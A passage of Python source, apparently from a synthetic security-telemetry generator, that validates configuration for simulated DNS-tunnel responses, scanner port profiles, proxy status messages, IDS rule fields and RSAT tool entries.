            Issue(
                "ERROR",
                "network_params.yaml (dns_tunnel_response_templates)",
                "dns_tunnel_response_templates must be a non-empty list",
            )
        )
    else:
        allowed_template_fields = {"token", "seq", "seq_hex", "edge"}
        for idx, template in enumerate(templates):
            if not isinstance(template, str) or "{token}" not in template:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (dns_tunnel_response_templates)",
                        f"entry {idx} must be a string containing '{{token}}'",
                    )
                )
                continue
            unknown_fields = {
                field
                for field in re.findall(r"\{([A-Za-z_][A-Za-z0-9_]*)\}", template)
                if field not in allowed_template_fields
            }
            if unknown_fields:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (dns_tunnel_response_templates)",
                        (
                            f"entry {idx} uses unsupported placeholder(s): "
                            f"{', '.join(sorted(unknown_fields))}"
                        ),
                    )
                )
                continue
            literal_text = re.sub(
                r"\{[A-Za-z_][A-Za-z0-9_]*\}",
                "",
                template,
            ).lower()
            if re.search(r"[a-z]{3,}", literal_text):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (dns_tunnel_response_templates)",
                        (
                            f"entry {idx} contains readable literal text; "
                            "DNS tunnel response templates should stay opaque"
                        ),
                    )
                )
    ttl_choices = net_params.get("dns_tunnel_ttl_choices", [])
    if not isinstance(ttl_choices, list) or not ttl_choices:
        result.issues.append(
            Issue(
                "ERROR",
                "network_params.yaml (dns_tunnel_ttl_choices)",
                "dns_tunnel_ttl_choices must be a non-empty list",
            )
        )
    else:
        schema_checks.append(
            (
                ttl_choices,
                DnsTunnelTtlEntry,
                "network_params.yaml (dns_tunnel_ttl_choices)",
            )
        )
        total_ttl_weight = _configured_entry_weight_total(ttl_choices)
        if not math.isfinite(total_ttl_weight):
            result.issues.append(
                Issue(
                    "ERROR",
                    "network_params.yaml (dns_tunnel_ttl_choices)",
                    "total dns_tunnel_ttl_choices weight must be finite",
                )
            )


def _validate_external_scanner_parameters(
    result: ValidationResult,
    net_params: dict[str, Any],
    schema_checks: list[SchemaCheck],
) -> None:
    """Check scanner and port weight totals while retaining malformed-entry handling."""
    from evidenceforge.config.schemas import (
        ExternalScannerPortProfile,
    )

    scanner_profiles = net_params.get("external_scanner_port_profiles", [])
    if scanner_profiles:
        schema_checks.append(
            (
                scanner_profiles,
                ExternalScannerPortProfile,
                "network_params.yaml (external_scanner_port_profiles)",
            )
        )
        total_profile_weight = _configured_entry_weight_total(scanner_profiles)
        if not math.isfinite(total_profile_weight):
            result.issues.append(
                Issue(
                    "ERROR",
                    "network_params.yaml (external_scanner_port_profiles)",
                    "total external_scanner_port_profiles weight must be finite",
                )
            )
        for idx, profile in enumerate(scanner_profiles):
            if not isinstance(profile, dict):
                continue
            ports = profile.get("ports", [])
            if not isinstance(ports, list):
                continue
            total_port_weight = _configured_entry_weight_total(ports)
            if not math.isfinite(total_port_weight):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (external_scanner_port_profiles)",
                        (
                            f"entry {idx} has non-finite cumulative port weight; "
                            "total per-profile port weight must be finite"
                        ),
                    )
                )


def _validate_dns_response_code_weights(
    result: ValidationResult,
    net_params: dict[str, Any],
) -> None:
    """Preserve response-code admission and ordered positive-total diagnostics."""
    rcode_weights = net_params.get("dns_tunnel_rcode_weights", {})
    allowed_rcodes = {"NOERROR", "NXDOMAIN", "SERVFAIL", "REFUSED"}
    if not isinstance(rcode_weights, dict) or not rcode_weights:
        result.issues.append(
            Issue(
                "ERROR",
                "network_params.yaml (dns_tunnel_rcode_weights)",
                "dns_tunnel_rcode_weights must be a non-empty mapping",
            )
        )
    else:
        total_weight = 0.0
        for rcode, weight in rcode_weights.items():
            if str(rcode).upper() not in allowed_rcodes:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (dns_tunnel_rcode_weights)",
                        f"unsupported rcode '{rcode}'",
                    )
                )
                continue
            if (
                not isinstance(weight, int | float)
                or weight <= 0
                or not math.isfinite(float(weight))
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (dns_tunnel_rcode_weights)",
                        f"weight for '{rcode}' must be a positive finite number",
                    )
                )
                continue
            total_weight += float(weight)
        if total_weight <= 0 or not math.isfinite(total_weight):
            result.issues.append(
                Issue(
                    "ERROR",
                    "network_params.yaml (dns_tunnel_rcode_weights)",
                    "response-code weights must have a positive finite total",
                )
            )


def _validate_proxy_connect_status_messages(
    result: ValidationResult,
    net_params: dict[str, Any],
) -> None:
    """Check status codes and source-native message pools in authored mapping order."""
    proxy_status_messages = net_params.get("proxy_connect_status_messages", {})
    if not isinstance(proxy_status_messages, dict) or not proxy_status_messages:
        result.issues.append(
            Issue(
                "ERROR",
                "network_params.yaml (proxy_connect_status_messages)",
                "proxy_connect_status_messages must be a non-empty mapping",
            )
        )
    else:
        for status_code, messages in proxy_status_messages.items():
            try:
                numeric_status = int(status_code)
            except (TypeError, ValueError):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (proxy_connect_status_messages)",
                        f"status code '{status_code}' must be an integer",
                    )
                )
                continue
            if numeric_status < 100 or numeric_status > 599:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (proxy_connect_status_messages)",
                        f"status code '{status_code}' must be between 100 and 599",
                    )
                )
                continue
            if isinstance(messages, str):
                message_list = [messages]
            elif isinstance(messages, list):
                message_list = messages
            else:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (proxy_connect_status_messages)",
                        f"messages for status {numeric_status} must be a string or list",
                    )
                )
                continue
            if not message_list or not all(
                isinstance(message, str) and message.strip() for message in message_list
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "network_params.yaml (proxy_connect_status_messages)",
                        f"messages for status {numeric_status} must be non-empty strings",
                    )
                )


def _validate_web_scan_ids(
    *,
    _record_ids_rule_identity: Callable[..., None],
    _validate_ids_numeric_field: Callable[..., None],
    _validate_ids_signature_predicate: Callable[..., None],
    result: ValidationResult,
) -> None:
    """Validate web scan ids in the established diagnostic order."""
    # --- Check: Web scan preset IDS configuration ---
    from evidenceforge.config.web_scan_presets import (
        list_preset_names,
        load_web_scan_presets,
        parse_positive_finite_rate,
    )

    scan_data = load_web_scan_presets()
    presets = scan_data.get("presets", {})
    _IDS_REQUIRED_FIELDS = {"sid", "message"}
    for name in list_preset_names():
        preset = presets.get(name, {})
        max_effective_rate = preset.get("max_effective_rate")
        if (
            max_effective_rate is not None
            and parse_positive_finite_rate(max_effective_rate) is None
        ):
            result.issues.append(
                Issue(
                    "ERROR",
                    "web_scan_presets.yaml",
                    f'Preset "{name}" max_effective_rate must be a positive finite number, got {max_effective_rate}',
                )
            )
        # Validate ids_ua
        if "ids_ua" in preset:
            ids_ua = preset["ids_ua"]
            if not isinstance(ids_ua, dict):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "web_scan_presets.yaml",
                        f'Preset "{name}" ids_ua must be a mapping, got {type(ids_ua).__name__}',
                    )
                )
            else:
                for field in _IDS_REQUIRED_FIELDS:
                    if field not in ids_ua:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_scan_presets.yaml",
                                f'Preset "{name}" ids_ua missing required field "{field}"',
                            )
                        )
                _record_ids_rule_identity(
                    "web_scan_presets.yaml",
                    ids_ua.get("sid"),
                    ids_ua.get("gid", 1),
                    ids_ua.get("message"),
                )
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_ua', ids_ua, "sid", required=True
                )
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_ua', ids_ua, "rev"
                )
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_ua', ids_ua, "priority"
                )
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_ua', ids_ua, "gid"
                )
                _validate_ids_signature_predicate(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_ua', ids_ua
                )
        # Validate ids_rate
        if "ids_rate" in preset:
            ids_rate = preset["ids_rate"]
            if not isinstance(ids_rate, dict):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "web_scan_presets.yaml",
                        f'Preset "{name}" ids_rate must be a mapping, got {type(ids_rate).__name__}',
                    )
                )
            else:
                for field in _IDS_REQUIRED_FIELDS:
                    if field not in ids_rate:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_scan_presets.yaml",
                                f'Preset "{name}" ids_rate missing required field "{field}"',
                            )
                        )
                _record_ids_rule_identity(
                    "web_scan_presets.yaml",
                    ids_rate.get("sid"),
                    ids_rate.get("gid", 1),
                    ids_rate.get("message"),
                )
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml",
                    f'Preset "{name}" ids_rate',
                    ids_rate,
                    "sid",
                    required=True,
                )
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_rate', ids_rate, "rev"
                )
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_rate', ids_rate, "priority"
                )
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_rate', ids_rate, "gid"
                )
                _validate_ids_signature_predicate(
                    "web_scan_presets.yaml", f'Preset "{name}" ids_rate', ids_rate
                )
                threshold = ids_rate.get("threshold")
                if threshold is not None and (not isinstance(threshold, int) or threshold < 1):
                    result.issues.append(
                        Issue(
                            "WARNING",
                            "web_scan_presets.yaml",
                            f'Preset "{name}" ids_rate threshold must be a positive integer, got {threshold}',
                        )
                    )
        # Validate per-path ids entries
        for i, path_entry in enumerate(preset.get("paths", [])):
            if isinstance(path_entry, dict) and "ids" in path_entry:
                path_ids = path_entry["ids"]
                if not isinstance(path_ids, dict):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "web_scan_presets.yaml",
                            f'Preset "{name}" path #{i + 1} ({path_entry.get("uri", "?")}) ids must be a mapping, got {type(path_ids).__name__}',
                        )
                    )
                    continue
                for field in _IDS_REQUIRED_FIELDS:
                    if field not in path_ids:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_scan_presets.yaml",
                                f'Preset "{name}" path #{i + 1} ({path_entry.get("uri", "?")}) ids missing "{field}"',
                            )
                        )
                _record_ids_rule_identity(
                    "web_scan_presets.yaml",
                    path_ids.get("sid"),
                    path_ids.get("gid", 1),
                    path_ids.get("message"),
                )
                path_context = f'Preset "{name}" path #{i + 1} ({path_entry.get("uri", "?")}) ids'
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", path_context, path_ids, "sid", required=True
                )
                _validate_ids_numeric_field("web_scan_presets.yaml", path_context, path_ids, "rev")
                _validate_ids_numeric_field(
                    "web_scan_presets.yaml", path_context, path_ids, "priority"
                )
                _validate_ids_numeric_field("web_scan_presets.yaml", path_context, path_ids, "gid")
                _validate_ids_signature_predicate("web_scan_presets.yaml", path_context, path_ids)


def _validate_rsat_tools(
    *,
    result: ValidationResult,
) -> None:
    """Validate rsat tools in the established diagnostic order."""
    # --- RSAT tools validation ---
    from evidenceforge.generation.activity.rsat_tools import load_rsat_tools

    rsat_tools = load_rsat_tools()
    _RSAT_REQUIRED = {"id", "snap_in", "command_line", "target_ports", "weight"}
    for tool in rsat_tools:
        tool_id = tool.get("id", "<unnamed>")
        missing = _RSAT_REQUIRED - set(tool.keys())
        if missing:
            result.issues.append(
                Issue(
                    "ERROR",
                    "rsat_tools.yaml",
                    f'Tool "{tool_id}" missing fields: {sorted(missing)}',
                )
            )
        if not isinstance(tool.get("weight", 0), int) or tool.get("weight", 0) < 1:
            result.issues.append(
                Issue(
                    "ERROR",
                    "rsat_tools.yaml",
                    f'Tool "{tool_id}" weight must be a positive integer',
                )
            )
        for i, port_info in enumerate(tool.get("target_ports", [])):
            if "port" not in port_info or "service" not in port_info:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "rsat_tools.yaml",
                        f'Tool "{tool_id}" target_ports[{i}] missing port or service',
                    )
                )
        for i, mod in enumerate(tool.get("loaded_modules", [])):
            if "path" not in mod:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "rsat_tools.yaml",
                        f'Tool "{tool_id}" loaded_modules[{i}] missing path',
                    )
                )
            elif "\\" not in mod["path"]:
                result.issues.append(
                    Issue(
                        "WARNING",
                        "rsat_tools.yaml",
                        f'Tool "{tool_id}" loaded_modules[{i}] path does not look like a Windows path',
                    )
                )
